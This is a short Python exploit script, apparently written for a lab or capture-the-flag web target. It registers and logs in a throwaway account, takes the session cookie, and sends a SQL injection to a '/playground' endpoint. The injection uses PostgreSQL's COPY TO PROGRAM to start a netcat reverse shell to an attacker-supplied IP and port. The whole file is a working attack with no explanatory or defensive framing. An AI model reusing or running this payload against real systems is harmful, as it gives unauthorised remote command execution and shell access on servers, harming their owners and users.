import requests
import random
import string
import argparse
parser = argparse.ArgumentParser()

parser.add_argument("-t", "--target", help="Target url")
parser.add_argument("-a", "--attacker", help="Attacker IP")
parser.add_argument("-p", "--port", help="Attacker Port")
args = parser.parse_args()

url = f"{args.target}/login"

accountname = ''.join(random.choices(string.ascii_letters, k=5))
password = ''.join(random.choices(string.ascii_letters, k=8))
print(f"Account created under name: {accountname}")
data = {
    "username": f"{accountname}",
    "password": f"{password}",
    "register": "Register"
}

requests.post(
    url,
    data=data,
)

data2 = {
    "username": f"{accountname}",
    "password": f"{password}",
    "login": "Login"
}

r = requests.post(
    url,
    data2,
    allow_redirects=False
)
token = r.cookies.get('session')

payload = f"{args.target}/playground?q=';%20COPY%20(SELECT%20'')%20TO%20PROGRAM%20'rm%20-f%20/tmp/f;mkfifo%20/tmp/f;cat%20/tmp/f|/bin/sh%20-i%202>%261|nc%20{args.attacker}%20{args.port}%20>/tmp/f'--"
print("Chaining SQL injection with RCE, check your listener")

requests.get(
    f"{payload}",
    cookies={
        'session': f"{token}"
    }
)

